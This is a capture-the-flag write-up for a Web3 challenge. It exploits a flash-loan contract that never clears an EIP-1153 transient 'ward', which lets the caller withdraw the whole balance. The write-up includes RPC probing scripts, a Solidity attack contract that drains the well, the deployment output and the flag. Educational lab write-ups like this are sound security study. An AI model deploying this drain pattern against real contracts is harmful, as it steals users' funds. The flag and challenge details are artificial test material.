# Apprentice's Mana Well (MCTF)

- **Category:** Blockchain / Web3
- **Target:** `nc 10.240.9.80 31337`, RPC `http://10.240.9.80:8545`
- **Flag:** `MCTF26{tr4ns13nt_w4rds_l1ng3r_d17ba4}`

The Setup contract considers the challenge solved when the Mana Well balance is zero. The Well has a flash loan that makes you a transient ward for the callback (EIP-1153 `TSTORE`/`TLOAD`) and then checks `balance >= oldBalance + fee`. The bug: it never clears that transient ward when the flash loan returns. Since `withdraw()` skips balance deduction for the active ward, I could flash-loan with zero fee, keep the ward, and drain the well in the same transaction.

## Asking the instance for details

```bash
printf 'info\n' | nc -w 5 10.240.9.80 31337
```

```text
id: Setup
rpc_port: 8545
chain_id: 31337
contract: 0xD509309c6ee274F1470927C24aF897f6D5D3dCA1
deployer: 0x5b5f3a8CF038Ec88416B614cB8677Be29E61c99e
```

## Reading the contracts off-chain

I hit the RPC directly for the Setup contract:

```python
python3 - <<'PY'
import requests
rpc='http://10.240.9.80:8545'
addr='0xD509309c6ee274F1470927C24aF897f6D5D3dCA1'
def rpc_call(method, params):
    r=requests.post(rpc,json={"jsonrpc":"2.0","id":1,"method":method,"params":params})
    return r.json()
print('code_len', len(rpc_call('eth_getCode',[addr,'latest'])['result']))
print('balance', rpc_call('eth_getBalance',[addr,'latest'])['result'])
PY
```

From the bytecode I pulled the selectors: `isSolved()` = `0x64d98f6e` → returns `balance(well) == 0`, and `well()` = `0xc0878f0c` → returns `0x3b718aa640cdae7a3672002b491b898885545af2`.

Then the Well itself:

```python
python3 - <<'PY'
import requests
rpc='http://10.240.9.80:8545'
well='0x3b718aa640cdae7a3672002b491b898885545af2'
def c(m,p):
    return requests.post(rpc,json={"jsonrpc":"2.0","id":1,"method":m,"params":p}).json()['result']
print('bal', c('eth_getBalance',[well,'latest']))
code=c('eth_getCode',[well,'latest'])
print('code_len', len(code))
PY
```

```text
bal 0x8ac7230489e80000   # 10 ETH
code_len 5520
```

Function selectors (4byte.directory):

```bash
curl -sS "https://www.4byte.directory/api/v1/signatures/?hex_signature=0x5296a431"
# flashLoan(uint256,bytes)

curl -sS "https://www.4byte.directory/api/v1/signatures/?hex_signature=0xbf333f2c"
# FEE_BPS()
```

Also present: `withdraw(uint256)` `0x2e1a7d4d`, `balanceOf(address)` `0x70a08231`, `deposit()` `0xd0e30db0`.

## What the bytecode told me

- `flashLoan(uint256,bytes)`:
  - requires transient ward slot 0 is zero (`TLOAD`), else reverts `A ward is already active`
  - computes `fee = amount * 10 / 10000`
  - sets transient ward to `msg.sender` (`TSTORE`)
  - calls `msg.sender` with callback selector `0x678d3ed4(amount, fee, data)`; requires callee has code (`EXTCODESIZE` check)
  - requires `address(this).balance >= oldBalance + fee`
  - **does not clear the transient ward**
- `withdraw(uint256)`:
  - if `msg.sender != ward`, deducts `balances[msg.sender]`
  - if `msg.sender == ward`, skips balance deduction (ward privilege)
  - sends ETH to `msg.sender`
- `deposit()` / receive: deposit requires no active ward; plain receive accepts ETH without crediting balance.

Transient storage lives for the whole transaction, so after `flashLoan` returns the caller is still ward and can `withdraw` the full well balance with no accounting deduction.

## The attack contract

This had to be done from a contract, not constructor-only — `flashLoan` requires the callback target's `extcodesize > 0`, and the callback happens during the constructor before code is deployed.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;
interface IWell {
    function flashLoan(uint256 amount, bytes calldata data) external;
    function withdraw(uint256 amount) external;
}
contract Attack {
    address owner;
    IWell well;
    constructor(address _well) { owner = msg.sender; well = IWell(_well); }
    function attack() external {
        well.flashLoan(0, "");                 // become transient ward, fee=0
        well.withdraw(address(well).balance);  // ward bypass: no balance deduction
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok);
    }
    fallback() external payable {} // handles 0x678d3ed4 callback
    receive() external payable {}
}
```

## Deploying and calling it

Compiled with `py-solc-x` (solc 0.8.28), deployed/called with web3.py:

```python
# /tmp/opencode/doit3.py (core flow)
acct=Account.create()
# fund via nc: printf 'fund <addr> 1\n' | nc -w 5 10.240.9.80 31337
# deploy Attack(well), then call attack()
```

```text
deploy 1
attack 1
well bal 0
solved True
```

Then the flag:

```bash
printf 'flag\n' | nc -w 5 10.240.9.80 31337
```

```text
| MCTF26{tr4ns13nt_w4rds_l1ng3r_d17ba4} |
```

## What I took from it

- EIP-1153 transient storage persists until the transaction ends, so a ward that isn't cleared stays useful after the flash loan callback returns.
- The ward privilege in `withdraw()` skipped `balances` accounting entirely — that was the drain primitive.
- The whole thing needed a deployed contract because of the `EXTCODESIZE` callback check; an EOA couldn't have done it.
